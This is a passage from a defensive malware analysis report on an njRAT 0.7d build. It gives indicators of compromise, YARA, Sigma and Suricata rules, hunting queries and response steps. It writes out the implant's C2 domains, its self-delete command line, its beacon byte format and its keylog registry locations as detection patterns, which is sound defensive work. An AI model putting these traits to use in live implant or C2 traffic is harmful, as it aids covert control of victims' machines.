| Collection | T1056.001 Keylogging | Static | 5.6.1 | YARA rule 2 (`$kl`); Sigma 7.3.2; I-08 | Play 002 | - |
| Collection | T1113 Screen Capture | Static | 5.6.2 | - | not hunted (no log artefact) | Behavioural only (operator command) |
| Command and Control | T1071.001 Web Protocols | **Observed** | 5.7.1 | YARA rule 1 (`$url_*`); Sigma 7.3.1; SID 1000103; I-14 to I-18 | Play 001 | HTTP content not captured |
| Command and Control | T1095 Non-Application Layer Protocol | Static (connect DNS Observed) | 5.7.2 | YARA rule 1; Sigma 7.3.1 (DNS side); SIDs 1000101 / 1000102; I-19, I-20 | Play 003 | No Sigma rule for the TCP connection itself (Sysmon EID 3 not captured) |
| Command and Control | T1571 Non-Standard Port | Static | 5.7.3 | SID 1000102; I-19 | Play 003 | - |
| Command and Control | T1132.001 Standard Encoding | Static | 5.7.4 | YARA rules 1 / 2 (`$victim` / `$nyan`); SID 1000101; I-20 | not hunted (IDS payload only) | - |
| Command and Control | T1105 Ingress Tool Transfer | Static | 5.7.5 | I-12 | not hunted (candidate follow-up) | No rule for `%TEMP%\tmp*.tmp.<ext>` started by a .NET parent |
| Exfiltration | T1041 Exfiltration Over C2 Channel | Static | 5.8.1 | SID 1000102 | Play 003 (same channel) | - |

Not mapped (no supporting code): T1622 Debugger Evasion, T1497.* Virtualization/Sandbox Evasion, T1678 Delay
Execution, T1685 Disable or Modify Tools, any persistence technique. capa's T1614.001 hint (keyboard layout) was
rejected: the layout is used to translate keystrokes, not to gate execution.

ATT&CK Navigator layer: [`attack_layer.json`](attack_layer.json) (ATT&CK 20, tactic per entry, score 2 = observed, 1 = static).

---

## 7. Detection engineering: IoCs, YARA and Sigma

Built from both the static results (ILSpy source, FLOSS, PE layout) and the dynamic results (Sysmon EID 22 /
`dns.tsv`, `procmon.csv`, `run_meta.json`). This case has no patched run (see Section 3.3), so no indicator is sourced as
"Observed (patched run)". All indicators are **Suspicious** pending TI/IR. The machine-readable list is
[`iocs.csv`](iocs.csv); rule files are in [`detections/`](detections).
Coverage and gaps per technique are in Section 6; hunting queries are in Section 8.

### 7.1 Indicators of compromise

**File**

| Id | Type | Value | Context / role | Source | Confidence |
|---|---|---|---|---|---|
| I-01 | SHA-256 | `08d404f0363aaf19a59fac7895f28d28bfa6972df00cded3cd6f3fa0d400dd1c` | Sample (njRAT stub) | Observed: `run_meta.json#launch`, `sample_info.json#sha256` | High |
| I-02 | SHA-1 | `73809ccb8956a77a24e54e0d12654fec1160a983` | Sample | Static: `pe.json#sha1` | High |
| I-03 | MD5 | `091452d705182920d645372278811fd8` | Sample | Static: `sample_info.json#md5` | High |
| I-04 | Imphash | `f34d5f2d4577ed6d9ceec516c1f5a744` | Generic .NET loader import table: **do not use alone** | Static: `pe.json#imphash` | Low |
| I-05 | PE trait | non-standard section `.dnmd` (11,776 bytes raw) holding a second copy of the .NET strings | Build/packer artefact; clustering hint | Static: `pe.json#sections`; FLOSS offsets 30688-32048 | Low |

This case has no dropped files, unpacked stages or patched copies.

**Host**

| Id | Type | Value | Context / role | Source | Confidence |
|---|---|---|---|---|---|
| I-06 | Mutex | `s981slcqvpg7` | Single-instance lock | Static: `Program.cs:29,141` | High |
| I-07 | Registry key | `HKCU\Software\s981slcqvpg7` | Keylog and plugin store, operator values | Static: `Program.cs:195-232,321,465` | High |
| I-08 | Registry value | `HKCU\Software\s981slcqvpg7\[kl]` | Keylog buffer (last 20 KB) | Static: `Keylogger.cs:32,213` | High |
| I-09 | Registry value | `HKCU\Software\s981slcqvpg7\<32 hex chars>` (REG_BINARY) | Cached operator plugin | Static: `Program.cs:580` | High |
| I-10 | Registry value | `HKCU\di` = `!` | njRAT start marker | Static: `Program.cs:133` | Medium |
| I-11 | Command line | `cmd.exe /C Y /N /D Y /T 1 & Del "<path to stub>"` (hidden window) | Uninstall / self-delete | Static: `Program.cs:472` | High |
| I-12 | File path | `%TEMP%\tmp*.tmp.<ext>`, `%TEMP%\tmp*.tmp.exe` | Payloads from `rn` / `up` | Static: `Program.cs:551,743` | Low (generic name) |
| I-13 | Process behaviour | windowless .NET process that loads `avicap32.dll` and resolves `*.juarabet99[.]co` | Behavioural pivot | Observed DNS + Static P/Invoke | Medium |

**Network**

| Id | Type | Value (defanged) | Context / role | Source | Confidence |
|---|---|---|---|---|---|
| I-14 | Domain | `m.juarabet99[.]co` | C2 and pre-C2 GET #1-#2 | **Observed:** `dns.tsv` at 10:04:49, 10:05:11, 10:07:48; Static: `Program.cs:25` | High |
| I-15 | Domain | `www.m.juarabet99[.]co` | Pre-C2 GET #3-#4 | **Observed:** `dns.tsv` 10:05:32, 10:05:53 | High |
| I-16 | Domain | `c2.m.juarabet99[.]co` | Pre-C2 GET #5-#6 | **Observed:** `dns.tsv` 10:06:14, 10:06:35 | High |
| I-17 | Domain | `backdoor.m.juarabet99[.]co` | Pre-C2 GET #7-#8 | **Observed:** `dns.tsv` 10:06:56, 10:07:17 | High |
| I-18 | URL | `hxxp://` and `hxxps://` + each of the 4 hosts (8 URLs, path `/`) | Pre-C2 web requests | Static: `Program.cs:62-114`; **Observed:** TCP :80/:443 attempts (`procmon.csv` TCP Reconnect, PID 2316) | Medium |
| I-19 | Endpoint | `m.juarabet99[.]co:443/tcp`, cleartext (no TLS) | Raw njRAT C2 | Static: `Program.cs:27,918`; C2 DNS Observed | High |
| I-20 | Payload | client's first bytes `<digits>\x00ll\|'\|'\|TllBTiBDQVRf` | Registration beacon | Static: `Program.cs:234-244,848` | High |
| I-21 | Payload | `\|'\|'\|` field separator, `<digits>\x00` framing | njRAT protocol (all builds) | Static: `Program.cs:31,848` | Medium |

There are no IP addresses. The only address seen (192.0.2.123) is FakeNet's lab answer, so it is excluded.

**Static-only indicators (not observed at runtime):** the mutex, all registry artefacts, the self-delete command
line, the `%TEMP%` payload names, and the TCP/443 beacon payload. Use them for hunting but do not over-weight them.
They were not seen because the C2 session never completed and `Start()` began as Procmon stopped (see Section 10.1).

### 7.2 YARA rules

The file [`detections/yara_08d404f0.yar`](detections/yara_08d404f0.yar) holds 2 rules. FLOSS confirmed every string below is present in the
sample (`floss.json#static_strings`).

```yara
/*
  MalLab case 20261220-164949_NjRat
  Sample: 08d404f0363aaf19a59fac7895f28d28bfa6972df00cded3cd6f3fa0d400dd1c (njRAT 0.7d "Lime" stub, VB.NET)
  All strings are .NET user-string-heap literals (UTF-16LE) as reported by FLOSS (floss.json static_strings, first copy
  at file offsets 16928-18288 in .text, second copy at 30688-32048 in the non-standard .dnmd section) and visible in
  ILSpy Program.cs:25-35, :62-114, :472. Revision 2 (2026-12-20): meta source/attack added (ATT&CK v20.1), scope split.
*/

rule MalLab_NjRAT_Lime_juarabet99_config
{
    meta:
        author = "MalLab agent"
        date = "2026-12-20"
        sha256 = "08d404f0363aaf19a59fac7895f28d28bfa6972df00cded3cd6f3fa0d400dd1c"
        description = "Campaign-specific njRAT 0.7d Lime build: plaintext config (host m.juarabet99.co, mutex/registry name s981slcqvpg7) plus pre-C2 WebClient URLs (c2./backdoor. subdomains)"
        scope = "file"
        source = "static"
        attack = "T1071.001, T1095, T1571"
        reference = "Program.cs:25-35 (config fields), Program.cs:62-114 (Main GETs); floss.json UTF-16LE strings"
        note = "Plaintext .NET strings: also matches the process memory of the running stub"
    strings:
        $host     = "m.juarabet99.co" wide
        $mutex    = "s981slcqvpg7" wide
        $url_c2   = "http://c2.m.juarabet99.co" wide
        $url_bd   = "https://backdoor.m.juarabet99.co" wide
        $split    = "|'|'|" wide
        $victim   = "TllBTiBDQVQ=" wide
    condition:
        uint16(0) == 0x5A4D and filesize < 200KB and
        $mutex and ($host or 1 of ($url_*)) and ($split or $victim)
}

rule MalLab_NjRAT_Lime_07d_stub_generic
{
    meta:
        author = "MalLab agent"
        date = "2026-12-20"
        sha256 = "08d404f0363aaf19a59fac7895f28d28bfa6972df00cded3cd6f3fa0d400dd1c"
        description = "njRAT 0.7d 'Lime' stub family traits independent of C2/campaign config: |'|'| splitter, choice-style self-delete cmd line, [kl] keylog registry value, 0.7d version, NYAN CAT default victim tag"
        scope = "file"
        source = "static"
        attack = "T1070.004, T1056.001, T1027.011"
        reference = "Program.cs:31-35, Program.cs:472 (Uninstall), Keylogger.cs:32"
        note = "Plaintext .NET strings: also matches the process memory of the running stub"
    strings:
        $split   = "|'|'|" wide
        $selfdel = "cmd.exe /C Y /N /D Y /T 1 & Del \"" wide
        $kl      = "[kl]" wide
        $tap     = "[TAP]" wide
        $ver     = "0.7d" wide
        $nyan    = "TllBTiBDQVQ=" wide
        $ns      = "Lime" ascii fullword
        $cam     = "capGetDriverDescriptionA" ascii
    condition:
        uint16(0) == 0x5A4D and filesize < 500KB and
        $split and $selfdel and $kl and 2 of ($tap, $ver, $nyan, $ns, $cam)
}
```

**Rule 1: `MalLab_NjRAT_Lime_juarabet99_config` (build-specific)**

- **Scope:** `file`. The strings are plaintext .NET literals, so the rule also matches the running process memory.
- **Condition:** a PE under 200 KB that contains the mutex, plus either the C2 host or a pre-C2 URL, plus either the
  separator or the victim tag.

| String | Value | Where it comes from | Why the author can't cheaply change it |
|---|---|---|---|
| `$host` | `m.juarabet99.co` (UTF-16LE) | Static: `Program.cs:25`; FLOSS offset 17028 (.text #US heap) | It is this build's C2: changing it needs a rebuild and new infrastructure |
| `$mutex` | `s981slcqvpg7` | Static: `Program.cs:29`; FLOSS 18224 | Per-build random name, reused as the registry key |
| `$url_c2`, `$url_bd` | `http://c2.m.juarabet99.co`, `https://backdoor.m.juarabet99.co` | Static: `Program.cs:92,114`; FLOSS 17232, 17402. **Observed** as DNS | Part of the pre-C2 block the builder added |
| `$split` | `\|'\|'\|` | Static: `Program.cs:31`; FLOSS 18250 | Protocol constant: changing it breaks the operator panel |
| `$victim` | `TllBTiBDQVQ=` | Static: `Program.cs:33`; FLOSS 18262 | Builder default tag "NYAN CAT" |

**Rule 2: `MalLab_NjRAT_Lime_07d_stub_generic` (family)**

- **Scope:** `file`.
- **Condition:** a PE under 500 KB that contains the separator, the self-delete command and `[kl]`, plus 2 of 5
  Lime traits.
- **Independence:** it does not depend on the C2 or the campaign config.

| String | Value | Where it comes from | Why it is stable |
|---|---|---|---|
| `$split` | `\|'\|'\|` | `Program.cs:31`; FLOSS 18250 | Protocol constant |
| `$selfdel` | `cmd.exe /C Y /N /D Y /T 1 & Del "` | `Program.cs:472`; FLOSS 17668 | Lime uninstall code, including its `choice` bug |
| `$kl` | `[kl]` | `Keylogger.cs:32`; FLOSS 16928 | Keylog value name the panel expects |
| `$tap`, `$ver`, `$nyan` | `[TAP]`, `0.7d`, `TllBTiBDQVQ=` | `Keylogger.cs` key map; `Program.cs:33,35`; FLOSS 17006, 18288, 18262 | Lime source defaults |
| `$ns`, `$cam` | `Lime` (namespace), `capGetDriverDescriptionA` (ASCII metadata) | .NET metadata; FLOSS 13974, 13223 | Source namespace and webcam P/Invoke |

**Validation**

- Both rules compile with yara-python 4.5.4 (revision 2).
- I checked the logic on a synthetic buffer. Both rules fire when all strings are present, rule 1 stops firing
  without the mutex, and neither fires without `MZ`.
- **The rules have not been validated in the guest against the real sample and the goodware slice**, because
  stage 5 did not run (see Section 10.2).
- FLOSS shows every string in the file on disk, so a hit on the sample is expected. Goodware hits are unknown.

### 7.3 Sigma rules

[`detections/`](detections) has three rules. Only the DNS rule comes from behaviour **observed** in this run. The other two
come from the static code and say `UNTESTED - behaviour not observed at runtime` in their descriptions.

#### 7.3.1 `sigma_dns_juarabet99.yml` (Observed)

```yaml
title: DNS Query For njRAT Lime Build Infrastructure (juarabet99.co)
id: 6f0d2a8e-4c1b-4f43-9e2a-08d404f03630
status: experimental
description: |
  Detects DNS lookups of m.juarabet99.co and its www./c2./backdoor. subdomains. In MalLab case 20261220-164949_NjRat
  the njRAT 0.7d sample (sha256 08d404f0...dd1c) queried all four names in sequence, each twice (http then https
  WebClient GET), then m.juarabet99.co again for the raw TCP/443 C2 (Observed: sysmon.json EID 22, fakenet.log lines 24-172).
  Indicators are Suspicious pending TI confirmation.
references:
  - https://github.com/Bashrc-007/mallab/tree/main/case-studies/njrat-0.7d-lime-08d404f0
author: MalLab agent
date: 2026-12-20
tags:
  - attack.command-and-control
  - attack.t1071.001
  - attack.t1095
logsource:
  product: windows
  category: dns_query
detection:
  selection:
    QueryName|endswith:
      - 'm.juarabet99.co'
  condition: selection
fields:
  - Image
  - QueryName
  - QueryResults
falsepositives:
  - Users browsing the juarabet99.co website (the domain may also host legitimate-looking web content); verify the requesting Image
level: high
```

- **Built from:** Sysmon EID 22 / `dns.tsv` rows 3-12 (observed). PID 2316 queried all four names twice each, then
  queried the C2 again.
- **Logsource needs:** Sysmon EID 22 (DNS query) or resolver logs.
- **ATT&CK v20.1:** T1071.001 and T1095 (Command and Control).
- **False positives:** users browsing the juarabet99 website. Check that the requesting Image is not a browser.
- **Level:** high.

#### 7.3.2 `sigma_njrat_keylog_registry.yml` (Static, untested)

```yaml
title: njRAT Keylog Buffer Or Plugin Stored In HKCU Software Registry Value
id: 9a41e3c7-5b28-4d0e-a1f6-08d404f03632
status: experimental
description: |
  Detects writes of the njRAT 0.7d keylogger buffer value "[kl]" under HKCU\Software\<registryName> (Keylogger.cs:32,
  Keylogger.WRK) and the build-specific key HKCU\Software\s981slcqvpg7 used for keylog, cached .NET plugins and operator
  values (Program.cs:199, :321). UNTESTED - behaviour not observed at runtime. Basis is STATIC: no registry write by the sample was captured in this lab run (procmon
  stopped before Start() executed; see report Gaps). Requires a Sysmon config that logs HKU\...\Software\* value sets.
references:
  - https://github.com/Bashrc-007/mallab/tree/main/case-studies/njrat-0.7d-lime-08d404f0
author: MalLab agent
date: 2026-12-20
tags:
  - attack.collection
  - attack.t1056.001
  - attack.defense-impairment
  - attack.t1112
logsource:
  product: windows
  category: registry_set
detection:
  selection_kl:
    TargetObject|contains: '\Software\'
    TargetObject|endswith: '\[kl]'
  selection_build:
    TargetObject|contains: '\Software\s981slcqvpg7'
  condition: 1 of selection_*
fields:
  - Image
  - TargetObject
  - Details
falsepositives:
  - Unlikely; "[kl]" as a value name is not used by common software
level: high
```

- **Built from:** the `[kl]` flush in `Keylogger.cs:32,213` and the key under `HKCU\Software\s981slcqvpg7` in
  `Program.cs:195-232` (static). It was not seen at runtime: there were no key presses, and Procmon stopped before
  `Start()`.
- **Logsource needs:** Sysmon EID 13, with a config that logs `HKU\*\Software\*` value sets.
- **ATT&CK v20.1:** T1056.001 (Collection) and T1112 (Defense Impairment).
- **False positives:** unlikely, because `[kl]` is not a common value name.
- **Level:** high.

#### 7.3.3 `sigma_njrat_selfdelete_cmd.yml` (Static, untested)

```yaml
title: njRAT-Style Self-Delete Via cmd Choice Delay
id: 2b7c5e1a-9d3f-4a60-8c71-08d404f03631
status: experimental
description: |
  Detects the njRAT/Bladabindi uninstall self-delete command line "cmd.exe /C Y /N /D Y /T 1 & Del "<self>"" (a CHOICE-style
  1-second delay followed by deleting the stub). UNTESTED - behaviour not observed at runtime. Basis is STATIC only: Lime.Program.Uninstall (Program.cs:472) in MalLab case
  20261220-164949_NjRat; it fires on C2 commands "un ~" / "up" and was not triggered during detonation (no C2 reply possible).
references:
  - https://github.com/Bashrc-007/mallab/tree/main/case-studies/njrat-0.7d-lime-08d404f0
author: MalLab agent
date: 2026-12-20
tags:
  - attack.stealth
  - attack.t1070.004
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\cmd.exe'
    - OriginalFileName: 'Cmd.Exe'
  selection_cli:
    CommandLine|contains|all:
      - '/C Y /N /D Y /T 1'
      - '& Del '
  condition: all of selection_*
fields:
  - ParentImage
  - CommandLine
falsepositives:
  - Rare; some installers use choice-based delays before deleting themselves. Review ParentImage location (e.g. %TEMP%, Downloads)
level: high
```

- **Built from:** `Program.Uninstall` at `Program.cs:472` (static). It only fires on the C2 commands `un ~` / `up`,
  and the lab had no C2 session.
- **Logsource needs:** Sysmon EID 1 or Security 4688, with the command line.
- **ATT&CK v20.1:** T1070.004 (Stealth). The hidden `cmd.exe` also matches T1059.003 and T1564.003.
- **False positives:** rare installers that use a choice-style delay before deleting themselves. Review ParentImage.
- **Level:** high.

**Validation**

- The YAML of all three rules parses.
- The tags use ATT&CK v20.1 tactic names.
- I did not run `sigma check`, because sigma-cli is not installed on the host. Older pySigma releases may warn about
  the new `stealth` / `defense-impairment` tactic tags.

### 7.4 Network signatures

[`detections/suricata_njrat_08d404f0.rules`](detections/suricata_njrat_08d404f0.rules) holds three Suricata rules. They are experimental and untested,
because the lab never completed a TCP session.

```
# MalLab case 20261220-164949_NjRat - njRAT 0.7d "Lime" (sha256 08d404f0...dd1c). Status: experimental, untested
# (the lab never completed a TCP session). Built from STATIC evidence: Program.Send (Program.cs:848-852, framing
# "<ascii length>\0<payload>"), Program.GetInfo (Program.cs:234-244, beacon "ll|'|'|" + Base64("NYAN CAT_"...)),
# and the OBSERVED DNS names (artifacts/dynamic/net/dns.tsv rows 3-12). Indicators are Suspicious pending TI/IR.

alert tcp $HOME_NET any -> $EXTERNAL_NET any (msg:"MALLAB njRAT Lime 0.7d registration beacon (ll + NYAN CAT tag)"; flow:established,to_server; content:"|00|ll|7c 27 7c 27 7c|TllBTiBDQVRf"; depth:48; pcre:"/^\d{1,9}\x00ll\|'\|'\|/"; reference:url,attack.mitre.org/techniques/T1095/; classtype:trojan-activity; sid:1000101; rev:1; metadata:mitre_attack T1095 T1132.001, case 20261220-164949_NjRat;)

alert tcp $HOME_NET any -> $EXTERNAL_NET 443 (msg:"MALLAB njRAT-style length-prefixed cleartext frame on TCP/443 (no TLS)"; flow:established,to_server; pcre:"/^\d{1,9}\x00[A-Za-z]{2,4}\|'\|'\|/"; classtype:trojan-activity; sid:1000102; rev:1; metadata:mitre_attack T1571 T1095, case 20261220-164949_NjRat;)

alert dns $HOME_NET any -> any any (msg:"MALLAB njRAT Lime build infrastructure DNS lookup (m.juarabet99.co)"; dns.query; content:"m.juarabet99.co"; nocase; endswith; classtype:trojan-activity; sid:1000103; rev:1; metadata:mitre_attack T1071.001, case 20261220-164949_NjRat;)
```

- `sid:1000101`: the registration beacon (`<digits>\0ll|'|'|TllBTiBDQVRf`), built from static `Program.cs:234-244,848-852`.
- `sid:1000102`: any njRAT-style cleartext frame on TCP/443, built from static `Program.Send`.
- `sid:1000103`: DNS for `*m.juarabet99.co`, built from **observed** `dns.tsv`.

Hunting queries for these behaviours are in Section 8.

---

## 8. Threat hunting

Sections 4 to 7 describe the build and how to detect it from now on; this section asks whether it has already reached
an environment. **Status: hypotheses and starter queries - not run against production data in this case study.**
Replace the `<index>` placeholders with your own data sources and run the positive controls in Section 8.6 before
reading any zero-row result as negative.

### 8.1 Hunt objective

- **Question:** Did the juarabet99 njRAT build (sha256 `08d404f0...dd1c`) run on, or reach its C2 from, any Windows
  endpoint or egress path in the last 60 days, and at which stage?
- **Scope:** Windows endpoints with Sysmon (EID 1/3/12/13/22) or an EDR, DNS resolver logs, web proxy and perimeter
  firewall logs. 60 days covers the compile date (2026-12-01) onwards.
- **Decision:** a hit -> host triage and IR handover (export `HKCU\Software\s981slcqvpg7` first, Section 9.1);
  no hit -> close with a coverage statement; missing data source -> record it as a visibility gap.

### 8.2 Plays

| Play | Focus | Data | ATT&CK v20.1 | Verdict tiers |
|---|---|---|---|---|
| 001 IoC sweep | 4 `juarabet99.co` names, 3 sample hashes, `s981slcqvpg7` | DNS, proxy, firewall, EDR, Sysmon | T1071.001 | hash / build key / `c2.` or `backdoor.` from a non-browser process = CRITICAL; `m.` or `www.m.` alone = MEDIUM until a second signal |
| 002 Implant registry footprint | `HKCU\Software\s981slcqvpg7`, `[kl]` value, `HKCU\di` = `!` | Sysmon 12/13, EDR registry events | T1112, T1027.011, T1056.001 | build key = CRITICAL; `[kl]` (+/- `di`) = HIGH; `di` = `!` alone = MEDIUM |
| 003 Cleartext C2 on TCP/443 | direct (non-proxied) 443 sessions to addresses resolved for the C2 name, not classified as TLS | DNS answers + firewall traffic | T1095, T1571 | non-TLS 443 = HIGH; other allowed sessions = MEDIUM (shared hosting possible) |

Name-pattern note (Inferred, not checked with TI): `juarabet99` looks like an online-gambling brand. Browsers may reach
`m.` / `www.m.` legitimately and DNS filtering may answer NXDOMAIN; treat those two names alone as MEDIUM at most.

### 8.3 Play 001 - IoC sweep

**Splunk (Sysmon / CIM-style field names)**

```spl
index=<dns_index> OR index=<proxy_index> OR index=<edr_index> OR index=<sysmon_index> earliest=-60d@d
("juarabet99.co" OR "08d404f0363aaf19a59fac7895f28d28bfa6972df00cded3cd6f3fa0d400dd1c"
 OR "73809ccb8956a77a24e54e0d12654fec1160a983" OR "091452d705182920d645372278811fd8" OR "s981slcqvpg7")
| rex field=_raw max_match=0 "(?i)(?<ioc>(?:backdoor\.|c2\.|www\.)?m\.juarabet99\.co|08d404f0[0-9a-f]{56}|s981slcqvpg7)"
| mvexpand ioc
| eval ioc=lower(ioc), process=coalesce(Image, process_name, "-"), src=coalesce(src_ip, src, host)
| stats count min(_time) AS first_seen max(_time) AS last_seen values(process) AS processes values(src) AS sources dc(host) AS hosts
  BY ioc index sourcetype
| convert ctime(first_seen) ctime(last_seen)
| sort - count
```

**Microsoft Defender XDR (KQL)**

```kql
let names = dynamic(["m.juarabet99.co","www.m.juarabet99.co","c2.m.juarabet99.co","backdoor.m.juarabet99.co"]);
let sha256 = "08d404f0363aaf19a59fac7895f28d28bfa6972df00cded3cd6f3fa0d400dd1c";
union
  (DeviceNetworkEvents | where Timestamp > ago(30d) | where RemoteUrl has "juarabet99.co"
     | project Timestamp, DeviceName, InitiatingProcessFileName, InitiatingProcessSHA256, RemoteUrl, RemoteIP, RemotePort),
  (DeviceProcessEvents | where Timestamp > ago(30d) | where SHA256 == sha256 or InitiatingProcessSHA256 == sha256
     | project Timestamp, DeviceName, FileName, FolderPath, ProcessCommandLine, AccountName)
| order by Timestamp asc
```

### 8.4 Play 002 - Implant registry footprint

**Splunk (Sysmon EID 12/13)**

```spl
index=<sysmon_index> sourcetype=*Sysmon* (EventCode=12 OR EventCode=13) earliest=-60d@d
(TargetObject="*\\Software\\s981slcqvpg7*" OR TargetObject="*\\Software\\*\\[kl]" OR (TargetObject="*\\di" Details="!"))
| eval build_key=if(match(TargetObject, "(?i)\\\\software\\\\s981slcqvpg7"), 1, 0),
       kl_value=if(match(TargetObject, "(?i)\\\\software\\\\[^\\\\]+\\\\\[kl\]$"), 1, 0),
       di_marker=if(match(TargetObject, "(?i)^hku\\\\[^\\\\]+\\\\di$") AND Details="!", 1, 0)
| stats count values(Image) AS processes values(TargetObject) AS targets max(build_key) AS build_key
        max(kl_value) AS kl_value max(di_marker) AS di_marker min(_time) AS first_seen BY host
| eval verdict=case(build_key=1, "CRITICAL", kl_value=1, "HIGH", di_marker=1, "MEDIUM")
| convert ctime(first_seen)
```

**Microsoft Defender XDR (KQL)**

```kql
DeviceRegistryEvents
| where Timestamp > ago(30d)
| where RegistryKey has @"\Software\s981slcqvpg7"
     or (RegistryKey has @"\Software\" and RegistryValueName == "[kl]")
     or (RegistryValueName == "di" and RegistryValueData == "!")
| project Timestamp, DeviceName, ActionType, RegistryKey, RegistryValueName, RegistryValueData,
          InitiatingProcessFileName, InitiatingProcessFolderPath, InitiatingProcessSHA256
```

### 8.5 Play 003 - Cleartext C2 on TCP/443

Two steps: collect the addresses your resolvers returned for the C2 name, then look for **allowed, direct** sessions
to them on 443 that the firewall did not classify as TLS.

```spl
index=<firewall_index> earliest=-60d@d dest_port=443 action=allowed
    [ search index=<dns_index> earliest=-60d@d "m.juarabet99.co"
      | rex field=_raw max_match=0 "(?<search>\b\d{1,3}(?:\.\d{1,3}){3}\b)"
      | mvexpand search | dedup search | fields search ]
| eval tls=if(match(lower(coalesce(app, service, "")), "ssl|tls|https"), 1, 0)
| stats count values(app) AS apps sum(bytes_out) AS bytes_out min(_time) AS first_seen BY src_ip dest_ip tls
| eval verdict=if(tls=0, "HIGH - non-TLS 443 to an address resolved for the C2 name", "MEDIUM - TLS session, possibly shared hosting")
| convert ctime(first_seen)
```

**Microsoft Defender XDR (KQL)** - non-browser processes talking to the names:

```kql
DeviceNetworkEvents
| where Timestamp > ago(30d)
| where RemoteUrl has "juarabet99.co"
| where InitiatingProcessFileName !in~ ("chrome.exe","msedge.exe","firefox.exe","iexplore.exe","opera.exe","brave.exe")
| summarize first_seen=min(Timestamp), last_seen=max(Timestamp), ports=make_set(RemotePort), urls=make_set(RemoteUrl)
    by DeviceName, InitiatingProcessFileName, InitiatingProcessSHA256
```

### 8.6 Before reading a zero as negative

- **Positive control:** run each query once with a known-present value (`microsoft.com` instead of `juarabet99.co`;
  `CurrentVersion` instead of `s981slcqvpg7`) over the last hour. Zero rows means the query or the data is broken.
- **Coverage:** confirm the data sources were ingesting for the whole window, and that Sysmon logs
  `HKU\<SID>\Software\*` value sets (many configs exclude them; Play 002 depends on it).
- **Correlation:** a host that appears in two plays within 24 h moves up one tier.
- **Promotion outlook:** Play 002 (exact key / value names, near-zero false positives) is the strongest candidate for a
  scheduled detection; Play 003 is better as a risk contributor than as a stand-alone alert.

---

## 9. Response and recommendations

What to do with a host that the hunt in Section 8 (or any detection in Section 7) finds.

### 9.1 Containment
1. Isolate matching hosts.
2. Preserve evidence before cleanup: export `HKCU\Software\s981slcqvpg7` for every profile (keylog and plugins,
   Section 3.2.2), take a memory image if possible, list and hash `%TEMP%\tmp*.tmp*` (Section 5.7.5).

### 9.2 Eradication and recovery
1. Kill the process and delete the executable; delete `HKCU\Software\s981slcqvpg7` and `HKCU\di` (Section 5.4.1).
2. Hunt for persistence added by second stages (Run keys, services, tasks, Startup items after the first infection
   time): the build itself has none (Section 5.2), but `rn` / `up` can run anything (Section 5.7.5).
3. Reset the credentials used on the host (the keylog shows which, Section 5.6.1), revoke sessions and tokens, and
   reimage if a second stage ran.

### 9.3 Blocking requests (need TI / IR confirmation)

| Indicator (Section 7.1) | Control | Justification |
|---|---|---|
| I-16, I-17 (`c2.m.`, `backdoor.m.juarabet99[.]co`) | DNS RPZ, proxy, NGFW web filter; add to your IoC feed | Contacted by the sample in the sandbox; names unusual for public content |
| I-14, I-15 (`m.`, `www.m.juarabet99[.]co`) | DNS RPZ, proxy; add to the IoC feed | C2 host; block the parent domain only once its ownership is understood |
| I-19 (cleartext TCP/443 to the C2) | Perimeter firewall: deny the addresses Play 003 resolves, after TI review | The C2 bypasses the proxy |
| I-01 to I-03 (hashes) | EDR block list, IoC feed | The sample itself |

### 9.4 Hardening
1. Force outbound web traffic through the proxy: the C2 socket ignores the system proxy (Section 5.7.2), so a
   default-deny for direct TCP/443 from workstations would have stopped the C2.
2. Extend Sysmon registry logging to `HKU\<SID>\Software\*` value sets on the Sysmon fleet; Play 002 and Sigma 7.3.2
   depend on it.

Hunting: run the plays in Section 8.

---

## 10. Limitations and next steps

### 10.1 Not determined, and why

| Gap | Effect | Next step |
|---|---|---|
| Guest had no default gateway; TCP never completed | C2 handshake, HTTP content and beacon bytes not captured | Fix gateway; re-detonate ≥300 s with a raw (non-TLS) FakeNet listener on 443 |
| `Start()` began as Procmon stopped (8 × ~21 s timeouts) | Mutex, `HKCU\di`, `[kl]` writes not seen at runtime | Longer run; simulate typing |
| YARA not validated in guest | TP/FP rates unknown | Re-run stage 5 after the VM snapshot issue |
| No TI lookups (offline lab) | Domain ownership, real IPs, hash prevalence unknown | Query TI (uploading the sample is the case owner's decision) |
| Plugins / second stages only come from C2 | Their capabilities unknown | Collect registry plugin blobs during IR |
| `.dnmd` section with duplicated .NET metadata strings | Purpose unknown (builder/protector artefact?); possible clustering trait | Inspect the CLI header / metadata directory RVA in the guest; compare with other Lime builds |
| No API-level trace | P/Invoke use (T1106) not confirmed individually | Optional: API monitor in a future run |
| Hunt plays not run against production data | No estate result | Run the plays with the checks in Section 8.6 |

### 10.2 Pipeline notes

- `case.json#error`: "Guest did not become ready (VMware Tools / autologon)" after the report stage, so YARA
  validation (stage 5) did not run.
- `dynamic_summary.md` listed PID 2316 twice (phantom root from Sysmon EID 22 `UtcTime` skew, see `kb/lessons.md`);
  there was one sample process.
- pe-sieve flagged 1 "patched" module in PID 2316: it is `clr.dll` (JIT/runtime stubs in a managed process), not an
  implant; 0 implanted PE/shellcode, 0 IAT hooks.
- Revision 1 was mapped to ATT&CK 16 (Defense Evasion); this edition re-maps it to ATT&CK v20.1.
- Public edition: environment-specific hunting content was replaced with generic Splunk / KQL queries; no technical finding changed.

### 10.3 Next steps

The third column of the Section 10.1 table lists the next step for each gap. In priority order: run the Section 8 hunt;
fix the lab gateway and re-detonate for at least 300 s with a raw (non-TLS) listener on 443, which would capture the
beacon and confirm the Static rows in Sections 5 and 7; then re-run the guest YARA validation (stage 5).

---

## Appendix A - Evidence index

| Artifact | What it proves | Cited in |
|---|---|---|
| `artifacts/static/dotnet_src/Lime/Program.cs`, `Keylogger.cs` (ILSpy) | Configuration, every capability and its code | 2.3, 3.2, 5, 7.1-7.4 |
| `artifacts/static/floss.json` | Every YARA string is present in the file; `.dnmd` duplicate strings | 2.1, 7.2 |
| `artifacts/static/sample_info.json`, `pe.json`, `sigcheck.csv`, `die.json` | Hashes, PE layout, signature, DIE family signature | 2.1, 2.2, 7.1 |
| `artifacts/static/capa.json` | No anti-analysis rule matched | 3.1 |
| `artifacts/dynamic/net/dns.tsv`, `fakenet.log`, `sysmon.json` (EID 22) | The four host names resolved in source order, then the C2 lookup | 4.1-4.3, 5.7.1, 7.1, 7.3.1 |
| `artifacts/dynamic/procmon.csv` | TCP connect attempts by PID 2316; no VM-artefact access; capture end time | 3.1, 4.1, 4.2, 5.7.1 |
